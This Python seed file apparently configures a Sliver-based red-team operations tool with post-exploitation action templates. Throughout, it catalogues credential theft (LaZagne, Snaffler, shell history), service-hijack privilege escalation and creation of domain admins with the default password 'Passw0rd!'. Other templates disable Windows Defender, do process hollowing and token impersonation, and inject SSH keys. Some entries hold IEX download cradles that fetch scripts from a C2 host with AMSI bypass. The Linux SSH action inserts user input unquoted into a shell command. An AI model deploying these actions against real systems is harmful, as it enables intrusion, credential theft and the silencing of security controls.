"""
Seed default action templates into the database.

To add a new action template, append a dict to DEFAULT_ACTIONS below.

Action template fields:
    id              Unique identifier (e.g. "win-collect-env", "linux-persist-ssh")
    name            Display name shown in the Operations UI
    group_name      Category group (e.g. "Collection", "Persistence", "Privilege Escalation")
    platform        Target OS: "windows" or "linux"
    description     Short description shown under the action name
    command_type    One of:
                      "execute"         - Run command directly (command = exe path, arguments = args list)
                      "upload_execute"  - Upload local file then execute (command = relative script path)
                      "powershell"      - Run via powershell.exe -EP Bypass (command = PS command string)
                      "python_module"   - Call a Python async function (command = "module.function_name")
    command         The executable, script path, PS command, or Python module path
    arguments       JSON-encoded list of arguments (or {} for python_module)
    requires_admin  Whether this action needs admin privileges on the target
    parameters      JSON-encoded list of parameter dicts for the UI form:
                      [{"name": "mode", "label": "Mode", "type": "select",
                        "options": ["basic", "extended"], "default": "extended"}]
                    Supported types: select, checkbox, textarea, password, number, text
                    Values are passed to the action via param__{action_id}__{param_name}

After adding entries here, restart the app and they'll be seeded automatically.
"""

import json
import logging
from ..core.database import get_db, execute_write

logger = logging.getLogger(__name__)

DEFAULT_ACTIONS = [
    # --- Windows: Discovery ---
    {
        "id": "win-discover-ps-history",
        "name": "Collect PS History",
        "group_name": "Discovery",
        "platform": "windows",
        "description": "Download PowerShell ConsoleHost_history.txt",
        "command_type": "python_module",
        "command": "collection.collect_ps_history",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "parameters": json.dumps([]),
    },
    {
        "id": "win-discover-env",
        "name": "Collect Env Vars",
        "group_name": "Discovery",
        "platform": "windows",
        "description": "Collect environment variables via Sliver get_env",
        "command_type": "python_module",
        "command": "collection.collect_env_vars",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "parameters": json.dumps([]),
    },
    {
        "id": "win-discover-files",
        "name": "Collect User Files",
        "group_name": "Discovery",
        "platform": "windows",
        "description": "Recursively collect interesting files from user directories",
        "command_type": "python_module",
        "command": "collection.collect_user_files",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "parameters": json.dumps([
            {"name": "max_file_size_mb", "label": "Max File Size (MB)", "type": "number", "default": "10"},
        ]),
    },
    {
        "id": "win-discover-root",
        "name": "Root Directory Listing",
        "group_name": "Discovery",
        "platform": "windows",
        "description": "List contents of C:\\ root directory",
        "command_type": "execute",
        "command": "cmd.exe",
        "arguments": json.dumps(["/c", "dir", "C:\\"]),
        "requires_admin": False,
        "parameters": json.dumps([]),
    },
    {
        "id": "win-discover-winpeas-v4",
        "name": "Run WinPEAS",
        "group_name": "Discovery",
        "platform": "windows",
        "description": "Execute WinPEAS for collection-focused enumeration",
        "command_type": "python_module",
        "command": "collection.run_winpeas",
        "arguments": json.dumps({}),
        "requires_admin": True,
        "parameters": json.dumps([
            {
                "name": "exec_method",
                "label": "Execution Method",
                "type": "select",
                "options": ["execute-assembly", "execute-shellcode"],
                "default": "execute-assembly",
            },
            {
                "name": "arguments",
                "label": "Checks (space-separated, empty = all)",
                "type": "text",
                "default": "windowscreds filesinfo browserinfo",
            },
            {
                "name": "fileanalysis",
                "label": "Include File Analysis (slow, runs separately with 30min timeout)",
                "type": "checkbox",
                "default": False,
            },
            {"name": "filepath", "label": "Binary Path", "type": "text", "default": "{scripts_dir}"},
        ]),
    },
    {
        "id": "win-discover-whoami",
        "name": "sa-whoami",
        "group_name": "Discovery",
        "platform": "windows",
        "description": "Current user, groups, and token privileges via sa-whoami BOF",
        "command_type": "python_module",
        "command": "execution.run_sa_whoami",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "parameters": json.dumps([]),
    },
    {
        "id": "win-discover-lazagne",
        "name": "Run LaZagne",
        "group_name": "Discovery",
        "platform": "windows",
        "description": "Upload and execute LaZagne for credential recovery, then remove binary",
        "command_type": "python_module",
        "command": "collection.run_lazagne",
        "arguments": json.dumps({}),
        "requires_admin": True,
        "sort_order": 15,
        "parameters": json.dumps([
            {"name": "filepath", "label": "Binary Path", "type": "text", "default": "{scripts_dir}"},
            {"name": "arguments", "label": "Arguments", "type": "text", "default": "all"},
        ]),
    },
    {
        "id": "win-discover-snaffler",
        "name": "Snaffler",
        "group_name": "Discovery",
        "platform": "windows",
        "description": "File share and credential hunting via Snaffler execute-assembly",
        "command_type": "python_module",
        "command": "execution.run_snaffler",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 16,
        "parameters": json.dumps([
            {"name": "filepath", "label": "Binary Path", "type": "text", "default": "{scripts_dir}"},
            {"name": "arguments", "label": "Arguments", "type": "text", "default": "-s"},
        ]),
    },
    {
        "id": "win-discover-group3r",
        "name": "Group3r",
        "group_name": "Discovery",
        "platform": "windows",
        "description": "Group Policy enumeration via Group3r execute-assembly",
        "command_type": "python_module",
        "command": "execution.run_group3r",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 17,
        "parameters": json.dumps([
            {"name": "filepath", "label": "Binary Path", "type": "text", "default": "{scripts_dir}"},
            {"name": "arguments", "label": "Arguments", "type": "text", "default": "-s -w -a 3"},
        ]),
    },
    # --- Windows: Privilege Escalation ---
    {
        "id": "win-privesc-sysinfo",
        "name": "Collect systeminfo",
        "group_name": "Privilege Escalation",
        "platform": "windows",
        "description": "Collect systeminfo output for wes-ng analysis",
        "command_type": "execute",
        "command": "systeminfo.exe",
        "arguments": json.dumps([]),
        "requires_admin": False,
        "parameters": json.dumps([]),
    },
    {
        "id": "win-privesc-winpeas-v4",
        "name": "Run WinPEAS",
        "group_name": "Privilege Escalation",
        "platform": "windows",
        "description": "Execute WinPEAS for full privilege escalation enumeration",
        "command_type": "python_module",
        "command": "collection.run_winpeas",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "parameters": json.dumps([
            {
                "name": "exec_method",
                "label": "Execution Method",
                "type": "select",
                "options": ["execute-assembly", "execute-shellcode"],
                "default": "execute-assembly",
            },
            {
                "name": "arguments",
                "label": "Checks (space-separated, empty = all)",
                "type": "text",
                "default": "",
            },
            {
                "name": "fileanalysis",
                "label": "Include File Analysis (slow, runs separately with 30min timeout)",
                "type": "checkbox",
                "default": False,
            },
            {"name": "filepath", "label": "Binary Path", "type": "text", "default": "{scripts_dir}"},
        ]),
    },
    {
        "id": "win-privesc-sharpup",
        "name": "SharpUp",
        "group_name": "Privilege Escalation",
        "platform": "windows",
        "description": "Run SharpUp to find privilege escalation vectors",
        "command_type": "python_module",
        "command": "execution.run_sharpup",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "parameters": json.dumps([
            {
                "name": "arguments",
                "label": "Arguments",
                "type": "text",
                "default": "audit",
            },
        ]),
    },
    {
        "id": "win-privesc-service",
        "name": "Service Binary Hijack",
        "group_name": "Privilege Escalation",
        "platform": "windows",
        "description": "Add current user to Administrators by hijacking a service binary path",
        "command_type": "python_module",
        "command": "execution.run_service_privesc",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 30,
        "parameters": json.dumps([
            {
                "name": "service_name",
                "label": "Service Name",
                "type": "text",
                "default": "SNMPTRAP",
            },
        ]),
    },
    # --- Windows: Persistence ---
    {
        "id": "win-persist-ligolo",
        "name": "Deploy Ligolo",
        "group_name": "Persistence",
        "platform": "windows",
        "description": "Upload and execute a Ligolo agent on the target",
        "command_type": "python_module",
        "command": "callback.deploy_ligolo",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 10,
        "parameters": json.dumps([
            {
                "name": "exec_method",
                "label": "Execution Method",
                "type": "select",
                "options": ["upload-execute", "sideload", "execute-shellcode"],
                "default": "upload-execute",
            },
            {"name": "filepath", "label": "Agent Path", "type": "text", "default": "{scripts_dir}"},
            {"name": "insecure", "label": "Insecure (skip TLS verify)", "type": "checkbox", "default": False},
        ]),
    },
    {
        "id": "win-persist-ssh",
        "name": "Add SSH Key",
        "group_name": "Persistence",
        "platform": "windows",
        "description": "Inject SSH public key into authorized_keys",
        "command_type": "python_module",
        "command": "persistence.run_persistence",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 20,
        "parameters": json.dumps([
            {"name": "ssh_public_key", "label": "SSH Public Key", "type": "textarea", "default": ""},
        ]),
    },
    {
        "id": "win-persist-admin",
        "name": "Create Admin User",
        "group_name": "Persistence",
        "platform": "windows",
        "description": "Create local admin user and add to Administrators, RDP, and WinRM groups",
        "command_type": "python_module",
        "command": "persistence.run_persistence",
        "arguments": json.dumps({}),
        "requires_admin": True,
        "sort_order": 30,
        "parameters": json.dumps([
            {"name": "admin_username", "label": "Username", "type": "text", "default": "svc_admin"},
            {"name": "admin_password", "label": "Password", "type": "password", "default": "Passw0rd!"},
        ]),
    },
    {
        "id": "win-persist-domain-admin",
        "name": "Create Domain Admin",
        "group_name": "Persistence",
        "platform": "windows",
        "description": "Create domain user and add to Domain Admins, Enterprise Admins, and local Administrators",
        "command_type": "python_module",
        "command": "persistence.run_persistence",
        "arguments": json.dumps({}),
        "requires_admin": True,
        "sort_order": 31,
        "parameters": json.dumps([
            {"name": "admin_username", "label": "Username", "type": "text", "default": "svc_admin"},
            {"name": "admin_password", "label": "Password", "type": "password", "default": "Passw0rd!"},
        ]),
    },
    {
        "id": "win-persist-elevate",
        "name": "Elevate Session User",
        "group_name": "Persistence",
        "platform": "windows",
        "description": "Add session user to Administrators, Remote Desktop Users, and Remote Management Users",
        "command_type": "python_module",
        "command": "persistence.run_persistence",
        "arguments": json.dumps({}),
        "requires_admin": True,
        "sort_order": 32,
        "parameters": json.dumps([]),
    },
    {
        "id": "win-persist-openssh",
        "name": "Enable OpenSSH",
        "group_name": "Persistence",
        "platform": "windows",
        "description": "Install and enable OpenSSH server service",
        "command_type": "python_module",
        "command": "persistence.run_persistence",
        "arguments": json.dumps({}),
        "requires_admin": True,
        "sort_order": 40,
        "parameters": json.dumps([]),
    },
    {
        "id": "win-persist-rdp",
        "name": "Enable RDP",
        "group_name": "Persistence",
        "platform": "windows",
        "description": "Enable Remote Desktop and open firewall port 3389",
        "command_type": "python_module",
        "command": "execution.run_enable_rdp",
        "arguments": json.dumps({}),
        "requires_admin": True,
        "sort_order": 50,
        "parameters": json.dumps([
            {
                "name": "restricted_admin",
                "label": "Enable Restricted Admin (pass-the-hash over RDP)",
                "type": "checkbox",
                "default": False,
            },
        ]),
    },
    {
        "id": "win-persist-winrm",
        "name": "Enable WinRM",
        "group_name": "Persistence",
        "platform": "windows",
        "description": "Enable WinRM via sharpsh (Enable-PSRemoting -Force)",
        "command_type": "python_module",
        "command": "execution.run_enable_winrm",
        "arguments": json.dumps({}),
        "requires_admin": True,
        "sort_order": 55,
        "parameters": json.dumps([]),
    },
    {
        "id": "win-persist-disable-defender",
        "name": "Disable Defender",
        "group_name": "Persistence",
        "platform": "windows",
        "description": "Disable Windows Defender real-time monitoring, IOAV, and IPS via sharpsh",
        "command_type": "python_module",
        "command": "execution.run_disable_defender",
        "arguments": json.dumps({}),
        "requires_admin": True,
        "sort_order": 56,
        "parameters": json.dumps([]),
    },
    # --- Windows: Execution ---
    {
        "id": "win-exec-impersonate",
        "name": "Impersonate Token",
        "group_name": "Execution",
        "platform": "windows",
        "description": "Impersonate a user token — subsequent commands run as the target user",
        "command_type": "python_module",
        "command": "execution.run_impersonate",
        "arguments": json.dumps({}),
        "requires_admin": True,
        "sort_order": 5,
        "parameters": json.dumps([
            {"name": "username", "label": "Username (HOSTNAME\\User or DOMAIN\\User)", "type": "text", "default": ""},
        ]),
    },
    {
        "id": "win-exec-hollow",
        "name": "Hollow",
        "group_name": "Execution",
        "platform": "windows",
        "description": "EarlyBird process hollowing — inject shellcode into a hollowed process",
        "command_type": "python_module",
        "command": "execution.run_hollow",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 10,
        "parameters": json.dumps([
            {"name": "process", "label": "Process to Hollow", "type": "text", "default": "WerFault.exe"},
            {"name": "shellcode_path", "label": "Shellcode Path", "type": "text", "default": "{scripts_dir}"},
        ]),
    },
    {
        "id": "win-discover-seatbelt",
        "name": "Seatbelt",
        "group_name": "Discovery",
        "platform": "windows",
        "description": "Run Seatbelt for host situational awareness and security auditing",
        "command_type": "python_module",
        "command": "execution.run_seatbelt",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 15,
        "parameters": json.dumps([
            {
                "name": "system_info",
                "label": "System Info (-group=system -q)",
                "type": "checkbox",
                "default": False,
            },
            {
                "name": "user_info",
                "label": "User Info (-group=user -q)",
                "type": "checkbox",
                "default": False,
            },
            {
                "name": "interesting",
                "label": "Interesting (ScheduledTasks PowerShellEvents LogonEvents ExplicitLogonEvents -q)",
                "type": "checkbox",
                "default": False,
            },
            {
                "name": "all_checks",
                "label": "All (-group=all)",
                "type": "checkbox",
                "default": False,
            },
        ]),
    },
    {
        "id": "win-privesc-check",
        "name": "PrivescCheck",
        "group_name": "Privilege Escalation",
        "platform": "windows",
        "description": "Run PrivescCheck.ps1 via PowerShell cradle with HTML report",
        "command_type": "python_module",
        "command": "execution.run_privesccheck",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 20,
        "parameters": json.dumps([
            {
                "name": "cradle",
                "label": "Cradle",
                "type": "text",
                "default": "IEX (New-Object Net.WebClient).DownloadString('http://{c2_ip}/PrivescCheck.ps1')",
            },
            {
                "name": "standard",
                "label": "Standard (-Extended)",
                "type": "checkbox",
                "default": False,
            },
            {
                "name": "heavy",
                "label": "Heavy (-Extended -Risky -Audit -Experimental)",
                "type": "checkbox",
                "default": False,
            },
        ]),
    },
    {
        "id": "win-privesc-check-sharpsh",
        "name": "PrivescCheck (sharpsh)",
        "group_name": "Privilege Escalation",
        "platform": "windows",
        "description": "Run PrivescCheck.ps1 via sharpsh (AMSI/CLM bypass, in-memory)",
        "command_type": "python_module",
        "command": "execution.run_privesccheck_sharpsh",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 21,
        "parameters": json.dumps([
            {
                "name": "script_url",
                "label": "PrivescCheck.ps1 URL",
                "type": "text",
                "default": "http://{c2_ip}/PrivescCheck.ps1",
            },
            {
                "name": "standard",
                "label": "Standard (-Extended)",
                "type": "checkbox",
                "default": False,
            },
            {
                "name": "heavy",
                "label": "Heavy (-Extended -Risky -Audit -Experimental)",
                "type": "checkbox",
                "default": False,
            },
        ]),
    },
    {
        "id": "win-adpeas",
        "name": "adPEAS",
        "group_name": "Privilege Escalation",
        "platform": "windows",
        "description": "AD enumeration via adPEAS.ps1 PowerShell cradle",
        "command_type": "python_module",
        "command": "execution.run_adpeas_cradle",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 22,
        "parameters": json.dumps([
            {
                "name": "cradle",
                "label": "Cradle",
                "type": "text",
                "default": "IEX (New-Object Net.WebClient).DownloadString('http://{c2_ip}/adPEAS.ps1')",
            },
        ]),
    },
    {
        "id": "win-adpeas-sharpsh",
        "name": "adPEAS (sharpsh)",
        "group_name": "Privilege Escalation",
        "platform": "windows",
        "description": "AD enumeration via adPEAS.ps1 through sharpsh (AMSI/CLM bypass)",
        "command_type": "python_module",
        "command": "adpeas.run_adpeas",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 23,
        "parameters": json.dumps([
            {
                "name": "script_url",
                "label": "adPEAS.ps1 URL",
                "type": "text",
                "default": "http://{c2_ip}/adPEAS.ps1",
            },
        ]),
    },
    # --- Linux: Discovery ---
    {
        "id": "linux-discover-history",
        "name": "Collect Bash History",
        "group_name": "Discovery",
        "platform": "linux",
        "description": "Download .bash_history from user home",
        "command_type": "execute",
        "command": "/bin/cat",
        "arguments": json.dumps(["$HOME/.bash_history"]),
        "requires_admin": False,
        "parameters": json.dumps([]),
    },
    {
        "id": "linux-discover-env",
        "name": "Collect Env Vars",
        "group_name": "Discovery",
        "platform": "linux",
        "description": "Collect environment variables",
        "command_type": "execute",
        "command": "/usr/bin/env",
        "arguments": json.dumps([]),
        "requires_admin": False,
        "parameters": json.dumps([]),
    },
    # --- Linux: Privilege Escalation ---
    {
        "id": "linux-privesc-linpeas",
        "name": "LinPEAS",
        "group_name": "Privilege Escalation",
        "platform": "linux",
        "description": "Upload and execute LinPEAS for enumeration",
        "command_type": "upload_execute",
        "command": "scripts/linpeas.sh",
        "arguments": json.dumps([]),
        "requires_admin": False,
        "parameters": json.dumps([]),
    },
    # --- Linux: Persistence ---
    {
        "id": "linux-persist-ssh",
        "name": "Add SSH Key",
        "group_name": "Persistence",
        "platform": "linux",
        "description": "Add SSH public key to authorized_keys",
        "command_type": "powershell",
        "command": "mkdir -p ~/.ssh && echo '{param.ssh_key}' >> ~/.ssh/authorized_keys && chmod 600 ~/.ssh/authorized_keys",
        "arguments": json.dumps([]),
        "requires_admin": False,
        "parameters": json.dumps([
            {"name": "ssh_key", "label": "SSH Public Key", "type": "textarea", "default": ""},
        ]),
    },
]

# IDs of actions that have been removed or renamed — cleaned up on seed
_STALE_BUILTIN_IDS = [
    "win-collect-ps-history",
    "win-collect-env",
    "win-collect-files",
    "win-collect-root",
    "win-collect-winpeas",
    "win-callback",
    "linux-collect-history",
    "linux-collect-env",
    # v2: WinPEAS and Ligolo reworked with exec_method/filepath params
    "win-discover-winpeas",
    "win-persist-ligolo",
    # v3: WinPEAS split fileanalysis into separate flag, updated defaults
    "win-privesc-winpeas",
    # v4: WinPEAS splits windowscreds into separate in-process run
    "win-discover-winpeas-v3",
    "win-privesc-winpeas-v3",
]


def seed_default_actions():
    """Insert default action templates if they don't already exist.

    Also removes stale built-in actions that have been renamed or deleted.
    """
    db = get_db()

    # Clean up stale built-in actions
    for stale_id in _STALE_BUILTIN_IDS:
        existing = db.execute(
            "SELECT id FROM action_templates WHERE id = ? AND is_builtin = 1",
            (stale_id,),
        ).fetchone()
        if existing:
            execute_write("DELETE FROM action_templates WHERE id = ?", (stale_id,))
            logger.info(f"Removed stale built-in action: {stale_id}")

    # Update existing built-in actions to match current definitions
    for action in DEFAULT_ACTIONS:
        existing = db.execute(
            "SELECT id FROM action_templates WHERE id = ? AND is_builtin = 1",
            (action["id"],),
        ).fetchone()
        if existing:
            execute_write(
                "UPDATE action_templates SET name=?, group_name=?, platform=?, description=?, "
                "command_type=?, command=?, arguments=?, requires_admin=?, parameters=?, sort_order=? "
                "WHERE id=? AND is_builtin=1",
                (
                    action["name"],
                    action["group_name"],
                    action["platform"],
                    action["description"],
                    action["command_type"],
                    action["command"],
                    action["arguments"],
                    action["requires_admin"],
                    action["parameters"],
                    action.get("sort_order", 100),
                    action["id"],
                ),
            )

    inserted = 0
    for action in DEFAULT_ACTIONS:
        existing = db.execute(
            "SELECT id FROM action_templates WHERE id = ?", (action["id"],)
        ).fetchone()
        if not existing:
            execute_write(
                "INSERT INTO action_templates (id, name, group_name, platform, description, "
                "command_type, command, arguments, requires_admin, parameters, sort_order, is_builtin) "
                "VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, 1)",
                (
                    action["id"],
                    action["name"],
                    action["group_name"],
                    action["platform"],
                    action["description"],
                    action["command_type"],
                    action["command"],
                    action["arguments"],
                    action["requires_admin"],
                    action["parameters"],
                    action.get("sort_order", 100),
                ),
            )
            inserted += 1
    if inserted:
        logger.info(f"Seeded {inserted} default action templates")
